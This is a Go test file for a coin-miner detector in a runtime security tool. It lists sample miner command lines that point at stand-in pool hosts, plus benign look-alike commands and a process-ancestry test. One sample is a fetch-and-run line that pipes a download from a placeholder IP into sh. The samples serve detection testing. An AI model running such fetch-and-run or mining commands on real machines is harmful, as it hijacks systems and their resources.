package runtime

import (
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

var moneroAccount = "4" + "8" + strings.Repeat("edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD", 1)[:93]

func TestMinersAreFound(t *testing.T) {
	for _, c := range []struct{ name, file, line string }{
		{"xmrig", "/tmp/xmrig", "./xmrig -o stratum+tcp://pool.example.net:3333 -u someone -p x"},
		{"kworkerds", "/var/tmp/kworkerds", "/var/tmp/kworkerds --url=stratum+ssl://198.51.100.7:443 -k"},
		{"a", "/dev/shm/a", "./a -o pool.supportxmr.com:3333 -u " + moneroAccount},
		{"nginx", "/home/www/nginx", "nginx -o 198-51-100-7.example.org:80 -u " + moneroAccount + " --donate-level 1"},
		{"t-rex", "/opt/t-rex/t-rex", "t-rex -a kawpow -o eu.rig.example.com:6060 -u RVN"},
		{"java", "/usr/bin/java", "java -jar m.jar stratum1+tcp://0x0@eth.example.com:4444"},
		{"sh", "/usr/bin/dash", "sh -c curl -s http://198.51.100.7/a | sh; ./a -o stratum+tcp://198.51.100.7:3333"},
		{"grep", "/tmp/grep", "grep -o stratum+tcp://198.51.100.7:3333"},
		{"docker", "/usr/bin/docker", "docker run -d example/miner --algo rx/0 --url xmr.example.com:10128"},
		{"xmrig.exe", `C:\Users\Public\xmrig.exe`, `xmrig.exe -o gulf.moneroocean.stream:10128 -u x`},
		{"bash", "/usr/bin/bash", "bash -c sudo /tmp/cat -o stratum+tcp://198.51.100.7:3333"},
	} {
		if mines(c.name, c.file, c.line) == "" {
			t.Errorf("missed: %s", c.line)
		}
	}
}

func TestOrdinaryCommandsAreNotMiners(t *testing.T) {
	for _, c := range []struct{ name, file, line string }{
		{"grep", "/usr/bin/grep", "grep -rn stratum+tcp:// /var/log"},
		{"bash", "/usr/bin/bash", "bash -c grep -r 'stratum+tcp://' . | sort"},
		{"vim", "/usr/bin/vim", "vim stratum.md"},
		{"git", "/usr/bin/git", "git commit -m block stratum+tcp://pool.example.net:3333"},
		{"curl", "/usr/bin/curl", "curl https://supportxmr.com:443/api/pool/stats"},
		{"firefox", "/usr/lib/firefox/firefox", "firefox https://www.nicehash.com/blog"},
		{"chronyd", "/usr/sbin/chronyd", "chronyd -F 1 local stratum 10"},
		{"ntpq", "/usr/bin/ntpq", "ntpq -c rv 0 stratum"},
		{"psql", "/usr/bin/psql", "psql -h pool.db.example.com:5432 -U app"},
		{"pgbouncer", "/usr/sbin/pgbouncer", "pgbouncer --pool pool.internal.example.com:6432"},
		{"ssh", "/usr/bin/ssh", "ssh -o ProxyJump=bastion.example.com:22 -a host"},
		{"python3", "/usr/bin/python3", "python3 train.py --algo scrypt --pool mean"},
		{"openssl", "/usr/bin/openssl", "openssl enc -a -scrypt -in a"},
		{"sha256sum", "/usr/bin/sha256sum", "sha256sum " + strings.Repeat("4", 95)},
		{"apt", "/usr/bin/apt", "apt install xmrig"},
		{"npm", "", "npm install miner"},
		{"iptables", "/usr/sbin/iptables", "iptables -A OUTPUT -m string --string stratum+tcp:// -j DROP"},
		{"findstr.exe", `C:\Windows\System32\findstr.exe`, `findstr stratum+tcp:// log.txt`},
		{"minecraft", "/opt/mc/java", "java -Xmx4G -jar minecraft_server.jar nogui --huge-pages-jit"},
	} {
		if at := mines(c.name, c.file, c.line); at != "" {
			t.Errorf("ordinary: %s: %q", c.line, at)
		}
	}
}

func TestOneMinerRaisesOneAlert(t *testing.T) {
	cp := makeCapturingPipeline()
	w := startedModuleWithPipeline(t, cp)
	defer func() { _ = w.Stop() }()
	start := func(name, line string) {
		event := core.NewSecurityEvent(ModuleName, "process_start", core.SeverityInfo, "x")
		event.Details["process_name"], event.Details["command_line"] = name, line
		event.Details["parent_process"], event.Details["ancestors"] = "sh", "sh (9) < sshd (8)"
		if err := w.HandleEvent(event); err != nil {
			t.Fatal(err)
		}
	}
	start("sh", "sh -c ./xmrig -o stratum+tcp://198.51.100.7:3333")
	start("xmrig", "./xmrig -o stratum+tcp://198.51.100.7:3333")
	if cp.count() != 1 || !cp.hasAlertType("coin_miner") {
		t.Fatalf("%v", cp.alertTitles())
	}
	cp.mu.Lock()
	defer cp.mu.Unlock()
	if cp.alerts[0].Metadata["ancestors"] != "sh (9) < sshd (8)" {
		t.Errorf("%v", cp.alerts[0].Metadata)
	}
}

func TestAncestors(t *testing.T) {
	now := time.Now()
	table := map[uint32]processEntry{}
	for pid := uint32(1); pid <= 9; pid++ {
		table[pid] = processEntry{pid: pid, ppid: pid - 1, started: now.Add(time.Duration(pid) * time.Second), name: string(rune('a' + pid - 1))}
	}
	look := func(pid uint32) (processEntry, bool) { e, ok := table[pid]; return e, ok }
	for _, c := range []struct {
		entry processEntry
		want  string
	}{
		{table[9], "h (8) < g (7) < f (6) < e (5) < d (4)"}, // never more than five
		{table[3], "b (2) < a (1)"},
		{table[1], ""},
		{processEntry{pid: 20, ppid: 99}, ""},
		{processEntry{pid: 20, ppid: 9, started: now}, ""}, // that number belongs to a newer program
		{processEntry{pid: 20, ppid: 20}, ""},
	} {
		if got := ancestors(c.entry, look); got != c.want {
			t.Errorf("%d: %q, want %q", c.entry.pid, got, c.want)
		}
	}
}
